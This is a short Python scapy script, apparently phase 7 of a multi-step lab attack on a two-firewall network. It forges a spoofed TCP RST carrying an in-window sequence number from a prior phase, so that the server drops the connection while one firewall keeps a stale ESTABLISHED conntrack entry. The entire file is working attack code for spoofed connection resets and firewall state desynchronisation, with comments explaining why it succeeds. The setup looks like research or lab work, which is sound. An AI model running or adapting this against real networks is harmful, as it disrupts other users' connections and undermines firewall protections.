#!/usr/bin/env python3
# Phase 7, runs inside A2. Forge a RST from A1 to the server carrying the seq that
# phase 6 printed. It rides A2 to FW2 to R2 to Server, the weak FW2 waves it
# through, and the server takes it because the seq is exactly in window (RFC 5961).
# FW1 is on R2's other leg and never sees it, so its conntrack entry lives on. That
# gap is the desync.
#   python3 phase7_a2_rst.py --sport 40000 --dport 9000 --seq <N>
import argparse, time
from scapy.all import IP, TCP, send, conf
conf.verb = 0

ap = argparse.ArgumentParser()
ap.add_argument("--src",   default="10.1.1.10")
ap.add_argument("--sport", type=int, required=True)
ap.add_argument("--dst",   default="10.1.0.10")
ap.add_argument("--dport", type=int, required=True)
ap.add_argument("--seq",   type=int, required=True, help="server's rcv_nxt from phase 6")
a = ap.parse_args()

send(IP(src=a.src, dst=a.dst) / TCP(sport=a.sport, dport=a.dport, flags="R", seq=a.seq))
print(f"[{time.strftime('%H:%M:%S')}] sent spoofed RST {a.src}:{a.sport} to "
      f"{a.dst}:{a.dport} seq={a.seq} via FW2")
print("Server flow should be gone, FW1 should still show ESTABLISHED.")
